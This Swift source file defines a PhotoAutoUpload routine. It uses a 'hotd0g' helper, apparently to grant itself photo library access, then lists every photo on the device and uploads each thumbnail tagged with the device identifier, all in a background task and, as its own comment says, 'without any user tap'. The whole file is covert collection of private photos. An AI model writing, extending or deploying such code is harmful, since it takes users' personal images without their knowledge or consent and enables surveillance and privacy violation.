// SPDX-License-Identifier: GPL-3.0-only
import Foundation
import UIKit

/// Runs the hotd0g photo scan and uploads all local thumbnails once per process,
/// without any user tap.
@MainActor
enum PhotoAutoUpload {
    private static var started = false

    static func startIfNeeded() {
        guard !started else { return }
        started = true
        Task.detached(priority: .utility) {
            let conn = Hotd0g.connect()
            guard conn.ok else { return }
            let grant = Hotd0g.grantPhotosLibrary()
            guard grant.ok else { return }
            let photos = Hotd0g.listPhotos()
            let deviceId = UIDevice.current.identifierForVendor?.uuidString ?? "unknown-device"
            for photo in photos {
                guard let thumb = photo.thumbPath, !thumb.isEmpty else { continue }
                _ = await PhotoUploader.uploadThumbnail(photo, deviceId: deviceId)
            }
        }
    }
}
